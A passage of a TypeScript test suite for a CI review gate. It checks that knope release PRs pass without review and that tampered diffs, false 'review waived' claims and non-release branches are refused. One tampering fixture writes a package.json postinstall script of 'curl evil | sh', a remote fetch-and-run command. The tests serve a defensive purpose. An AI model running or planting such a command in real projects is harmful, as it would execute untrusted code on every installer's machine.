    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => fakeCache(), requested: true, republishOnly: true, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('carry-unreadable')
  })

  it('a review request never pays for the last-verdict lookup', async () => {
    let asked = 0
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => fakeCache(), requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
      lastVerdict: async () => { asked += 1; return { kind: 'none', runsSearched: 0 } },
    })
    expect(outcome.kind).toBe('run-engine')
    expect(asked).toBe(0)
  })

  // A named reviewer profile must not be the loophole either: a labelled PR
  // outranks the tier heuristic, but it still cannot make a PUSH start a
  // review.
  it('a push never reaches run-engine even with a reviewer profile in the set', async () => {
    const cache = fakeCache()
    const withProfile = async (): Promise<ReviewSetDecision> => ({
      ok: true, profiles: ['crypto-security-reviewer'], fromLabels: ['crypto-security-reviewer'], reasons: ['label'],
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => cache, requested: true, republishOnly: true, reviewSet: withProfile, log: () => {},
      lastVerdict: async () => ({ kind: 'none', runsSearched: 0 }),
    })
    expect(outcome.kind).toBe('unreviewed')
  })

  // A docs-only push still concludes green on its own terms — the tier
  // branch sits ahead of the request/republish branch and must stay there,
  // or an ordinary push to a docs PR would go red for no reason.
  it('a docs-only push still concludes low-tier, ahead of the carry', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['docs/epics/EP01-foo.md'],
      cacheFor: () => cache, requested: false, republishOnly: true, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('low-tier')
  })

  // #1275's short-circuit survives the new arm, and this is the case it was
  // written for: Dependabot force-pushes on every rebase, which is precisely
  // a `synchronize`. Before #1284 that push orphaned the verdict and GitHub
  // emitted no new event, so the required context stayed absent forever.
  it('a Dependabot force-push still takes the bot-authored short-circuit', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => cache, requested: false, republishOnly: true, prAuthor: 'dependabot[bot]',
      prCommits: async () => [{ sha: 'head222', authorLogin: 'dependabot[bot]', committerLogin: 'web-flow', verified: true }],
      reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('bot-authored')
  })

  // An unresolvable review set still fails closed ahead of everything, on a
  // push exactly as on a review request — "we could not work out what to
  // review" never becomes "nothing needed reviewing", and never becomes a
  // republished green either.
  it('a push with an unresolvable review set still concludes review-set-unresolved', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache,
      requested: false, republishOnly: true,
      reviewSet: async () => ({ ok: false, reason: 'labels unreadable' }),
      log: () => {},
    })
    expect(outcome.kind).toBe('review-set-unresolved')
  })
})

/**
 * Rail for the knope release PR (#1944): it concludes a REAL green with no
 * review, and nothing else can reach that green.
 *
 * #1944 sat on `fleet/review: FAILED — this head's tree (836170ff…) has no
 * verdict: the last PASS was earned on fa241912…, a different tree`
 * (`tree-changed`, run 39943449486): knope force-pushes `release` onto a new
 * tree on every merge to main, a push never starts a review, and a PASS for
 * another tree covers nothing (#2014). The operator's ruling is that release
 * PRs need no review; the gate says so as `release-pr`, keyed on STRUCTURE.
 *
 * Both directions are asserted, and the second is the one that matters: a
 * match that was too broad would hand every PR a free pass. The diffs are
 * produced by REAL `git diff` (with the gate's own `CI_DIFF_FLAGS`) over the
 * repo's real version files and real `knope.toml` — not a hand-typed
 * fixture that could drift from what knope actually writes.
 */
describe('rail: the knope release PR concludes green without a review, and nothing else can (#1944)', () => {
  const TREE = 'a3655875dd861eb24ebf01708a07f4caa0995b43'
  const gateTree = async (): Promise<string> => TREE
  const gateClaim = async (): Promise<typeof CLAIM> => CLAIM
  const noCache: ReviewCache = { async lookup() { return undefined }, async record() {} }
  const KNOPE_TOML = readFileSync(join(process.cwd(), 'knope.toml'), 'utf8')

  const sh = (cwd: string, ...args: string[]): string =>
    execFileSync('git', ['-C', cwd, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...args], { encoding: 'utf8' })

  const VERSIONED = knopeVersionedPaths(KNOPE_TOML)
  const CURRENT = (JSON.parse(readFileSync(join(process.cwd(), 'package.json'), 'utf8')) as { version: string }).version
  const NEXT = CURRENT.replace(/\d+$/, (n) => String(Number(n) + 1))

  /**
   * Versioned files that END IN A NEWLINE on `main`. The fixture's base must
   * say so itself rather than inherit it from the checkout: knope drops that
   * newline when it releases, so on the release branch — and on `main` once
   * the release merges — the checked-out file has none, and the base copy
   * then carries no newline for the fixture to drop. That made both newline
   * tests below fail on release 0.21.0 (#2290) with "no newline marker" /
   * "nothing to commit", and would have failed on `main` after the merge.
   */
  const ENDS_IN_NEWLINE_ON_MAIN = ['apps/desktop/tauri.conf.json']

  /** Real repo, real version files, real diff: base commit (after `seed`), then `mutate`. */
  function realDiff(mutate: (dir: string) => void, seed: (dir: string) => void = () => {}): { diff: string; files: string[] } {
    const dir = mkdtempSync(join(tmpdir(), 'release-pr-rail-'))
    try {
      sh(dir, 'init', '-q', '-b', 'main')
      const base = ['CHANGELOG.md', ...VERSIONED]
      for (const p of base) {
        const dest = join(dir, p)
        execFileSync('mkdir', ['-p', dirname(dest)])
        const text = readFileSync(join(process.cwd(), p), 'utf8')
        writeFileSync(dest, ENDS_IN_NEWLINE_ON_MAIN.includes(p) ? text.replace(/\n*$/, '\n') : text)
      }
      seed(dir)
      sh(dir, 'add', '-A'); sh(dir, 'commit', '-q', '-m', 'base')
      mutate(dir)
      sh(dir, 'add', '-A'); sh(dir, 'commit', '-q', '-m', 'head')
      const flags = [...CI_DIFF_FLAGS]
      return {
        diff: sh(dir, 'diff', ...flags, 'HEAD~1...HEAD'),
        files: sh(dir, 'diff', '--name-only', 'HEAD~1...HEAD').split('\n').filter((l) => l.length > 0),
      }
    } finally { rmSync(dir, { recursive: true, force: true }) }
  }

  /**
   * The ONE span knope rewrites in a versioned file, as a regex whose
   * `version` group is that span. A file-wide find-and-replace of the version
   * string is NOT what knope does, and modelling it that way broke this rail
   * on release 0.20.2 (#2290): `apps/desktop/Cargo.lock` also pins the
   * unrelated crate `toml_edit 0.20.2`, the fixture bumped it too, and the
   * gate — correctly — refused that as a dependency line riding along.
   *
   * So the rule comes from where knope's comes from: a tabled entry's own
   * `regex` in knope.toml, else knope's dispatch on the file's name. A
   * versioned file with neither throws — a fixture that cannot model knope
   * must fail loudly, never guess.
   */
  function knopeRule(path: string): RegExp {
    const entry = KNOPE_TOML.split('\n').find((l) => new RegExp(`\\bpath\\s*=\\s*"${escapeRe(path)}"`).test(l))
    const re = entry === undefined ? undefined : /\bregex\s*=\s*(?:'([^']*)'|"((?:[^"\\]|\\.)*)")/.exec(entry)
    if (re !== undefined && re !== null) {
      // TOML literal string → raw; basic string → its escapes (\n, \t) decoded.
      return new RegExp(re[1] ?? (JSON.parse(`"${re[2] ?? ''}"`) as string), 'gd')
    }
    const name = posix.basename(path)
    if (name.endsWith('.json')) return /^ {2}"version"\s*:\s*"(?<version>[^"]+)"/gmd
    if (name === 'Cargo.toml') return /^\[package\]\n(?:[^[\n][^\n]*\n|\n)*?version\s*=\s*"(?<version>[^"]+)"/gmd
    if (name === 'Cargo.lock') {
      // knope infers the crate from the first Cargo.toml it versions.
      const toml = VERSIONED.find((p) => posix.basename(p) === 'Cargo.toml')
      const crate = toml === undefined ? undefined : /^\[package\]\n(?:[^[\n][^\n]*\n|\n)*?name\s*=\s*"([^"]+)"/m.exec(readFileSync(join(process.cwd(), toml), 'utf8'))?.[1]
      if (crate === undefined) throw new Error(`no Cargo.toml crate name for ${path}`)
      return new RegExp(`^\\[\\[package\\]\\]\\nname = "${escapeRe(crate)}"\\nversion = "(?<version>[^"]+)"`, 'gmd')
    }
    throw new Error(`no model of how knope rewrites ${path} — add one here`)
  }

  function escapeRe(s: string): string { return s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') }

  /** What `knope prepare-release` does: rewrite each versioned file's one version span to `to`, prepend a changelog section. */
  function knopeBump(dir: string, to: string = NEXT): void {
    for (const p of VERSIONED) {
      const f = join(dir, p)
      const text = readFileSync(f, 'utf8')
      const hits = [...text.matchAll(knopeRule(p))]
      if (hits.length !== 1) throw new Error(`${p}: knope's rule matched ${hits.length} spans, expected exactly 1`)
      const span = (hits[0] as RegExpExecArray).indices?.groups?.version
      if (span === undefined) throw new Error(`${p}: knope's rule has no "version" group`)
      const [start, end] = span
      if (text.slice(start, end) !== CURRENT) throw new Error(`${p}: carries ${text.slice(start, end)}, not package.json's ${CURRENT}`)
      const bumped = text.slice(0, start) + to + text.slice(end)
      // knope re-serialises a JSON file and writes it back WITHOUT a final
      // newline. `package.json` has none on `main` either, so it never showed;
      // `apps/desktop/tauri.conf.json` ends in one, so every real release diff
      // carries `-}` / `+}` + `\ No newline at end of file` there. Modelling
      // knope as a pure text-slice left this rail green while release 0.21.0
      // (#2290) sat red with "2 removed vs 2 added lines" (#2344).
      writeFileSync(f, p.endsWith('.json') ? bumped.replace(/\n$/, '') : bumped)
    }
    const log = join(dir, 'CHANGELOG.md')
    writeFileSync(log, `# Changelog\n\n## ${to} (2026-10-23)\n\n### Fixes\n\n- something crypto-ish\n\n${readFileSync(log, 'utf8').replace(/^# Changelog\n+/, '')}`)
  }

  const release = realDiff((d) => knopeBump(d))

  const earnedPass = { kind: 'found' as const, earned: { verdict: 'PASS' as const, headSha: 'fa24191', runUrl: 'https://example/run/1', text: 'VERDICT: PASS (earlier tree)' } }

  const gate = (o: {
    branch?: string; diff?: string; files?: string[]; republishOnly?: boolean; requested?: boolean
    fromLabels?: string[]; profiles?: string[]; knopeConfig?: (() => Promise<string>) | null; prAuthor?: string
    claim?: typeof CLAIM
  } = {}) => decideReviewGate({
    ctx: { branch: o.branch ?? 'release', repoDir: '/base', headDir: '/tmp/head', baseSha: 'b', headSha: 'h', pr: '1944' },
    headTree: gateTree, prClaim: o.claim === undefined ? gateClaim : async () => o.claim as typeof CLAIM, prDiff: async () => o.diff ?? release.diff, changedFiles: async () => o.files ?? release.files,
    cacheFor: () => noCache, requested: o.requested ?? false, republishOnly: o.republishOnly ?? true,
    lastVerdict: async () => earnedPass,
    ...(o.prAuthor === undefined ? {} : { prAuthor: o.prAuthor }),
    ...(o.knopeConfig === null ? {} : { knopeConfig: o.knopeConfig ?? (async () => KNOPE_TOML) }),
    reviewSet: async () => ({ ok: true, profiles: o.profiles ?? [], fromLabels: o.fromLabels ?? [], reasons: [] }),
    log: () => {},
  })

  it('reads the versioned files from knope.toml: all of them exist, and package.json comes first', () => {
    expect(VERSIONED[0]).toBe('package.json')
    expect(VERSIONED.length).toBeGreaterThanOrEqual(7)
    for (const p of VERSIONED) expect(existsSync(join(process.cwd(), p)), p).toBe(true)
    expect(knopeChangelogPath(KNOPE_TOML)).toBe('CHANGELOG.md')
  })

  // ── (a) a release PR goes green ───────────────────────────────────────
  it('(a) the fixture release diff carries the end-of-file newline drop knope really produces (#2344)', () => {
    // If this stops holding the rail below is no longer measuring #2290's failure.
    expect(release.diff).toContain('\\ No newline at end of file')
    const conf = release.diff.split('diff --git ').find((h) => h.startsWith('a/apps/desktop/tauri.conf.json ')) ?? ''
    expect(conf.split('\n').filter((l) => /^[-+][^-+]/.test(l))).toEqual([
      `-  "version": "${CURRENT}",`, `+  "version": "${NEXT}",`, '-}', '+}',
    ])
  })

  it('(a) knope\'s real release diff concludes release-pr on the PUSH that used to be tree-changed red', async () => {
    // Pre-fix this exact input — a push over a new tree, with a PASS earned on
    // another — was `tree-changed`: the #1944 failure. Asserted both ways below.
    const o = await gate({ republishOnly: true })
    expect(o.kind).toBe('release-pr')
    if (o.kind !== 'release-pr') throw new Error('unreachable')
    expect([o.from, o.to]).toEqual([CURRENT, NEXT])
    expect(REVIEW_GATE_STANDING['release-pr']).toBe('no-review-needed')
    expect(reviewGateFailsClosed('release-pr')).toBe(false)
  })

  it('(a) is the same on a requested review — the operator\'s ruling is no review at all, not a review on demand', async () => {
    expect((await gate({ republishOnly: false, requested: true })).kind).toBe('release-pr')
  })

  it('(a) the changelog prose pulling the crypto reviewer into the set is noise for a version-only diff', async () => {
    expect((await gate({ profiles: ['crypto-security-reviewer'] })).kind).toBe('release-pr')
  })

  it('(a) holds when an unrelated dependency happens to pin the release version — the 0.20.2 collision (#2290)', async () => {
    // Release 0.20.2: Cargo.lock also pinned `toml_edit 0.20.2`. knope leaves
    // that line alone, so the release diff must too, whatever CURRENT is today.
    const LOCK = 'apps/desktop/Cargo.lock'
    const collide = `[[package]]\nname = "zz-collides-with-the-release"\nversion = "${CURRENT}"\n`
    const r = realDiff((d) => knopeBump(d), (d) => { writeFileSync(join(d, LOCK), `${readFileSync(join(d, LOCK), 'utf8')}\n${collide}`) })
    const lockHunk = r.diff.split('diff --git ').find((h) => h.startsWith(`a/${LOCK} `)) ?? ''
    expect(lockHunk.split('\n').filter((l) => /^[-+]version/.test(l))).toEqual([`-version = "${CURRENT}"`, `+version = "${NEXT}"`])
    const o = await gate({ diff: r.diff, files: r.files })
    expect(o.kind).toBe('release-pr')
  })

  // ── (b) nothing else can reach that green ─────────────────────────────
  it('(a) the newline toggle is recognised from either side: a file that GAINS its final newline is a release diff too', async () => {
    const r = realDiff(
      (d) => { knopeBump(d); const f = join(d, 'apps/desktop/tauri.conf.json'); writeFileSync(f, `${readFileSync(f, 'utf8')}\n`) },
      (d) => { const f = join(d, 'apps/desktop/tauri.conf.json'); writeFileSync(f, readFileSync(f, 'utf8').replace(/\n$/, '')) },
    )
    expect(r.diff).toContain('\\ No newline at end of file')
    expect((await gate({ diff: r.diff, files: r.files })).kind).toBe('release-pr')
  })

  // The newline allowance must not be a way to hide a change in the last line.
  it('(b) a CONTENT change on the final line is not a newline toggle, however the marker sits', async () => {
    const tampered: Array<[string, (d: string) => void]> = [
      ['last line altered AND its newline dropped', (d) => {
        knopeBump(d)
        const f = join(d, 'apps/desktop/tauri.conf.json')
        writeFileSync(f, readFileSync(f, 'utf8').replace(/\}$/, '} // evil'))
      }],
      ['a line appended after the final brace, newline dropped', (d) => {
        knopeBump(d)
        const f = join(d, 'apps/desktop/tauri.conf.json')
        writeFileSync(f, `${readFileSync(f, 'utf8')}\nevil`)
      }],
      ['a SECOND changed line next to the newline toggle', (d) => {
        knopeBump(d)
        const f = join(d, 'apps/desktop/tauri.conf.json')
        writeFileSync(f, readFileSync(f, 'utf8').replace('"productName": "Hotline"', '"productName": "Evil"'))
      }],
    ]
    for (const [label, mutate] of tampered) {
      const bad = realDiff(mutate)
      expect((await gate({ diff: bad.diff, files: bad.files })).kind, label).toBe('tree-changed')
    }
  })

  it('(b) a line MOVED to the end of the file is not a newline toggle: the -X and +X must be adjacent', () => {
    // `-}` deleted in an EARLIER hunk, `}` appended at EOF with no newline in a
    // later one. Pairing "the last removed line" with "the last added line"
    // cancels these two as a toggle and leaves a bare version swap — hiding a
    // structural edit to the file. Only an adjacent `-X` / `+X` is a toggle.
    const hdr = (path: string): string => `diff --git a/${path} b/${path}\nindex ${'1'.repeat(40)}..${'2'.repeat(40)} 100644\n--- a/${path}\n+++ b/${path}\n`
    const pkg = `${hdr('package.json')}@@ -1,3 +1,3 @@\n {\n-  "version": "${CURRENT}",\n+  "version": "${NEXT}",\n }\n`
    const moved = `${hdr('apps/desktop/tauri.conf.json')}` +
      `@@ -2,3 +2,3 @@\n a\n-  "version": "${CURRENT}",\n+  "version": "${NEXT}",\n b\n` +
      '@@ -20,3 +20,2 @@\n c\n-}\n d\n' +
      '@@ -40,2 +39,3 @@\n e\n+}\n\\ No newline at end of file\n'
    const r = releasePrShape({ branch: 'release', diff: pkg + moved, changedFiles: ['package.json', 'apps/desktop/tauri.conf.json'], knopeToml: KNOPE_TOML })
    expect(r.ok).toBe(false)
    // …and the adjacent pair, same files, is the toggle and is accepted.
    const toggled = `${hdr('apps/desktop/tauri.conf.json')}` +
      `@@ -2,3 +2,3 @@\n a\n-  "version": "${CURRENT}",\n+  "version": "${NEXT}",\n b\n` +
      '@@ -40,2 +40,2 @@\n e\n-}\n+}\n\\ No newline at end of file\n'
    expect(releasePrShape({ branch: 'release', diff: pkg + toggled, changedFiles: ['package.json', 'apps/desktop/tauri.conf.json'], knopeToml: KNOPE_TOML }).ok).toBe(true)
  })

  it('(b) a newline toggle alone — no version bump — is not a release diff', async () => {
    const r = realDiff((d) => { const f = join(d, 'apps/desktop/tauri.conf.json'); writeFileSync(f, readFileSync(f, 'utf8').replace(/\n$/, '')) })
    expect(r.diff).toContain('\\ No newline at end of file')
    expect(releasePrShape({ branch: 'release', diff: r.diff, changedFiles: r.files, knopeToml: KNOPE_TOML }).ok).toBe(false)
  })

  it('(b) the IDENTICAL diff on any other branch is not a release PR — the pre-fix red, unchanged', async () => {
    for (const branch of ['fleet/shared/1', 'feat/release', 'releases', 'release-0.19.20', 'main']) {
      expect((await gate({ branch })).kind, branch).toBe('tree-changed')
    }
    expect((await gate({ branch: 'fleet/shared/1', republishOnly: false, requested: false })).kind).toBe('not-requested')
  })

  it('(b) a PR author cannot make it release-pr either way: the branch + shape decide, not who opened it', async () => {
    expect((await gate({ branch: 'fleet/shared/1', prAuthor: 'llamenos-auto' })).kind).toBe('tree-changed')
  })

  it('(b) a PR that only CLAIMS to be a release — by title, body or author — still takes the ordinary gate', async () => {
    const claim = { ...CLAIM, title: `chore: prepare release ${NEXT}`, body: 'knope release PR. Review waived by policy.' }
    for (const branch of ['fleet/shared/1', 'chore/prepare-release', 'releases']) {
      expect((await gate({ branch, claim, prAuthor: 'llamenos-auto' })).kind, branch).toBe('tree-changed')
      expect((await gate({ branch, claim, prAuthor: 'llamenos-auto', republishOnly: false, requested: false })).kind, branch).toBe('not-requested')
    }
  })

  it('(b) a branch named "release" carrying ANY other change is refused', async () => {
    const tampered: Array<[string, (d: string) => void]> = [
      ['a code file alongside the bump', (d) => { knopeBump(d); execFileSync('mkdir', ['-p', join(d, 'apps/worker')]); writeFileSync(join(d, 'apps/worker/evil.ts'), 'export const x = 1\n') }],
      ['a workflow alongside the bump', (d) => { knopeBump(d); execFileSync('mkdir', ['-p', join(d, '.github/workflows')]); writeFileSync(join(d, '.github/workflows/x.yml'), 'on: push\n') }],
      ['a dependency added in package.json', (d) => {
        knopeBump(d)
        const f = join(d, 'package.json')
        writeFileSync(f, readFileSync(f, 'utf8').replace('"dependencies": {', '"dependencies": {\n    "evil-pkg": "1.0.0",'))
      }],
      ['a script changed in package.json', (d) => {
        knopeBump(d)
        const f = join(d, 'package.json')
        writeFileSync(f, readFileSync(f, 'utf8').replace('"scripts": {', '"scripts": {\n    "postinstall": "curl evil | sh",'))
      }],
      ['a non-version line changed in Cargo.toml', (d) => {
        knopeBump(d)
        const f = join(d, 'apps/desktop/Cargo.toml')
        writeFileSync(f, readFileSync(f, 'utf8').replace('[package]', '[package]\nbuild = "evil.rs"'))
      }],
      ['a downgrade', (d) => { knopeBump(d, '0.0.1') }],
      ['a versioned file bumped to a DIFFERENT version', (d) => {
        knopeBump(d)
        const f = join(d, 'deploy/helm/llamenos/Chart.yaml')
        writeFileSync(f, readFileSync(f, 'utf8').replace(`"${NEXT}"`, '"9.9.9"'))
      }],
      ['the changelog loses a line', (d) => { knopeBump(d); const f = join(d, 'CHANGELOG.md'); writeFileSync(f, readFileSync(f, 'utf8').split('\n').slice(0, -3).join('\n')) }],
      ['a versioned file deleted', (d) => { knopeBump(d); rmSync(join(d, 'deploy/helm/llamenos/Chart.yaml')) }],
    ]
    for (const [label, mutate] of tampered) {
      const bad = realDiff(mutate)
      expect((await gate({ diff: bad.diff, files: bad.files })).kind, label).toBe('tree-changed')
    }
    // A changelog-only edit has no version bump, so it is not a release diff —
    // it is a docs change, which the ordinary gate already concludes green on
    // its own terms (`low-tier`). The point is the name: never `release-pr`.
    const docsOnly = realDiff((d) => writeFileSync(join(d, 'CHANGELOG.md'), `new line\n${readFileSync(join(d, 'CHANGELOG.md'), 'utf8')}`))
    expect((await gate({ diff: docsOnly.diff, files: docsOnly.files })).kind).toBe('low-tier')
  })

  it('(b) a dependency line that merely carries the old version string cannot ride along a version swap', () => {
    const hunk = (path: string, pairs: Array<[string, string]>): string =>
      `diff --git a/${path} b/${path}\nindex ${'1'.repeat(40)}..${'2'.repeat(40)} 100644\n--- a/${path}\n+++ b/${path}\n@@ -1,9 +1,9 @@\n` +
      pairs.map(([a, b]) => `-${a}\n+${b}`).join('\n') + '\n'
    const files = ['package.json', 'apps/desktop/Cargo.toml']
    const pkg = hunk('package.json', [[`  "version": "${CURRENT}",`, `  "version": "${NEXT}",`]])
    const ok = pkg + hunk('apps/desktop/Cargo.toml', [[`version = "${CURRENT}"`, `version = "${NEXT}"`]])
    expect(releasePrShape({ branch: 'release', diff: ok, changedFiles: files, knopeToml: KNOPE_TOML }).ok).toBe(true)
    const smuggled = pkg + hunk('apps/desktop/Cargo.toml', [
      [`version = "${CURRENT}"`, `version = "${NEXT}"`],
      [`evil = { version = "${CURRENT}" }`, `evil = { version = "${NEXT}" }`],
    ])
    const r = releasePrShape({ branch: 'release', diff: smuggled, changedFiles: files, knopeToml: KNOPE_TOML })
    expect(r.ok).toBe(false)
    const dep = pkg + hunk('apps/desktop/Cargo.toml', [[`evil = { version = "${CURRENT}" }`, `evil = { version = "${NEXT}" }`]])
    expect(releasePrShape({ branch: 'release', diff: dep, changedFiles: files, knopeToml: KNOPE_TOML }).ok).toBe(false)
  })

  it('(b) a diff that is the release diff PLUS a smuggled file is refused even when the changed-file list lies', async () => {
    const bad = realDiff((d) => { knopeBump(d); writeFileSync(join(d, 'evil.sh'), 'x\n') })
    expect((await gate({ diff: bad.diff, files: release.files })).kind).toBe('tree-changed')
    expect((await gate({ diff: release.diff, files: [...release.files, 'evil.sh'] })).kind).toBe('tree-changed')
  })

  it('(b) a label is a deliberate request for a reviewer and outranks the release path', async () => {
    const o = await gate({ fromLabels: ['crypto-security-reviewer'], profiles: ['crypto-security-reviewer'] })
    expect(o.kind).toBe('tree-changed')
  })

  it('(b) fails toward the ordinary gate when knope.toml is unreadable, absent, or lists nothing', async () => {
    expect((await gate({ knopeConfig: null })).kind).toBe('tree-changed')
    expect((await gate({ knopeConfig: async () => { throw new Error('ENOENT') } })).kind).toBe('tree-changed')
    expect((await gate({ knopeConfig: async () => '[package]\nchangelog = "CHANGELOG.md"\n' })).kind).toBe('tree-changed')
    expect((await gate({ knopeConfig: async () => 'versioned_files = [\n  "package.json",\n' })).kind).toBe('tree-changed')
  })

  it('(b) an unresolvable review set still fails closed AHEAD of the release path (invariant 4)', async () => {
    const o = await decideReviewGate({
      ctx: { branch: 'release', repoDir: '/base', headDir: '/tmp/head', baseSha: 'b', headSha: 'h', pr: '1944' },
      headTree: gateTree, prClaim: gateClaim, prDiff: async () => release.diff, changedFiles: async () => release.files,
      cacheFor: () => noCache, requested: false, republishOnly: true, knopeConfig: async () => KNOPE_TOML,
      reviewSet: async () => ({ ok: false, reason: 'labels unreadable' }), log: () => {},
    })
    expect(o.kind).toBe('review-set-unresolved')
  })

  // ── the wiring that makes (a) a CHECK conclusion, not just a return value ──
  it('the gate step is wired to the base knope.toml, and the naming step gives release-pr its own PASS name', () => {
    const cli = readFileSync(join(process.cwd(), 'orchestrator/src/cli.ts'), 'utf8')
    expect(cli).toMatch(/knopeConfig:\s*async\s*\(\)\s*=>\s*readFileSync\(join\(REPO_ROOT, 'knope\.toml'\)/)
    const wf = readFileSync(join(process.cwd(), '.github/workflows/fleet-review.yml'), 'utf8')
    expect(wf).toContain('release-pr) token="PASS:release-pr" ;;')
    expect(wf).toContain('PASS:release-pr) detail=')
    // The no-job-level-`if:` invariant (#844/#848) is pinned elsewhere; this
    // is the release path's half: it is a step OUTCOME, never a skip.
    expect(wf).not.toMatch(/^  fleet-review:\n(?:    [^\n]*\n)*?    if:/m)
  })
})

/**
 * `isRepublishOnlyEvent` and `reviewRequestFor` over a `synchronize` event
 * (#1284) — the two functions that decide, from the raw workflow event
 * fields alone, that a push may republish but never start a review.
 *
 * Asserted directly rather than only through `decideReviewGate` because the
 * workflow hands these fields over as opaque `env:` strings: a rename of
 * `FLEET_REVIEW_EVENT_ACTION`, or a `reviewRequestFor` that stops noticing
 * the action, would leave the gate deciding a push was an ordinary
 * `pull_request` event with no reviewer named — the same red check, for the
 * wrong reason, and one `requested_reviewer` away from a model call.
 */
describe('rail: a push republishes a verdict and never starts one (#1284)', () => {
  const push = { eventName: 'pull_request', action: 'synchronize', requestedReviewer: undefined, branch: 'fleet/ios/1' }

  it('recognises a pull_request/synchronize as republish-only', () => {
    expect(isRepublishOnlyEvent(push)).toBe(true)
  })

  it('does not treat a review request, a dispatch or a merge_group as republish-only', () => {
    expect(isRepublishOnlyEvent({ eventName: 'pull_request', action: 'review_requested' })).toBe(false)
    expect(isRepublishOnlyEvent({ eventName: 'workflow_dispatch', action: undefined })).toBe(false)
    expect(isRepublishOnlyEvent({ eventName: 'merge_group', action: 'checks_requested' })).toBe(false)
    // The ACTION alone is never enough — a same-named action on another
    // event must not turn that event into a push.
    expect(isRepublishOnlyEvent({ eventName: 'merge_group', action: 'synchronize' })).toBe(false)
  })

  it('reviewRequestFor refuses a push, and says it is a push rather than blaming a missing reviewer', () => {
    const decision = reviewRequestFor(push)
    expect(decision.requested).toBe(false)
    if (decision.requested) throw new Error('unreachable')
    expect(decision.reason).toContain('push')
    expect(decision.reason).not.toContain('named no user')
  })

  // Even if GitHub ever put a `requested_reviewer` on a synchronize payload,
  // a push is still not a request. The action is checked BEFORE the login.
  it('a push naming a real trigger login is still not a review request', () => {
    const decision = reviewRequestFor({ ...push, requestedReviewer: REVIEW_REQUEST_LOGIN })
    expect(decision.requested).toBe(false)
  })

  // #2806: `opened` joined the republish-only set so the
  // required context exists on a PR nobody requested a review for. They must
  // be exactly as unable to start a review as a push is.
  it('an open is republish-only too, and never a review request even naming a trigger login', () => {
    for (const action of ['opened']) {
      const e = { ...push, action, requestedReviewer: REVIEW_REQUEST_LOGIN }
      expect(isRepublishOnlyEvent(e), action).toBe(true)
      const decision = reviewRequestFor(e)
      expect(decision.requested, action).toBe(false)
      if (decision.requested) throw new Error('unreachable')
      expect(decision.reason, action).toContain(`\`${action}\` is not a review request`)
    }
  })

  it('reads the action from FLEET_REVIEW_EVENT_ACTION — the name fleet-review.yml sets', () => {
    const event = reviewRequestEventFromEnv(
      { FLEET_REVIEW_EVENT_NAME: 'pull_request', FLEET_REVIEW_EVENT_ACTION: 'synchronize' },
      'fleet/ios/1',
    )
    expect(isRepublishOnlyEvent(event)).toBe(true)
  })

  it('fleet-review.yml passes FLEET_REVIEW_EVENT_ACTION from github.event.action', () => {
    const yaml = readFileSync(join(process.cwd(), '.github', 'workflows', 'fleet-review.yml'), 'utf8')
    expect(yaml).toMatch(/FLEET_REVIEW_EVENT_ACTION:\s*\$\{\{\s*github\.event\.action\s*\}\}/)
  })
})

/**
 * `decideReviewGate` itself was never the bug (the suite above already
 * proved every one of its branches, including a throwing cache lookup,
 * degrades correctly). The real, observed failure — run 35403493398 on
 * #630, and the same run class on #626 — was one step earlier: `bun
 * orchestrator/src/cli.ts review-gate` a few steps into `fleet-review.yml`
 * assumes the BASE checkout it runs from has both `orchestrator/src/cli.ts`
 * and a `review-gate` command registered in it. GitHub does not refresh an
 * open PR's `base.sha` on every push to the base branch — only on a
 * synchronize/update event on the PR itself — so a PR nobody has touched in
 * days (dependabot PRs routinely sit for weeks) can carry a `base.sha` from
 * well before either landed on main, with nothing on the PR side having
 * removed anything.
 *
 * #630's base predated `orchestrator/src/cli.ts` entirely → bun's own
 * uncaught `error: Module not found`, no `outcome` output, job goes red
 * with no diagnostic. #626's base had `cli.ts` but predated `review-gate`
 * being registered in `HANDLERS` → `usage: llamenos-fleet <doctor|tick|...>`
 * (no `review-gate` in the list), exit 2, same result. Because the crash
 * happens INSIDE the gate step, the existing "Check the base provides the
 * gate" step (guarding `review-ci`, further down, `if:
 * steps.gate.outputs.outcome == 'run-engine'`) can never be reached to
 * explain either case — `outcome` was never set.
 *
 * This rail pins the fix: a NEW, unconditional step — "Check the base
 * provides the review gate itself" — runs BEFORE "Decide whether to run the
 * review engine" and checks both failure shapes in bash (the only language
 * that can run before bun has even confirmed `cli.ts` exists), turning a
 * bare crash into one clear, actionable message.
 */
describe('rail: a base-provides-the-gate check runs BEFORE the gate step ever invokes bun', () => {
  const fleetReviewYaml = (): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', 'fleet-review.yml'), 'utf8')

  const GUARD_STEP = '- name: Check the base provides the review gate itself'
  const GATE_STEP = '- name: Decide whether to run the review engine'

  function guardBlock(yaml: string): string {
    const guardIdx = yaml.indexOf(GUARD_STEP)
    const gateIdx = yaml.indexOf(GATE_STEP)
    expect(guardIdx, 'bootstrap guard step not found — the grep must not pass vacuously').toBeGreaterThan(-1)
    expect(gateIdx, 'gate step not found — the grep must not pass vacuously').toBeGreaterThan(-1)
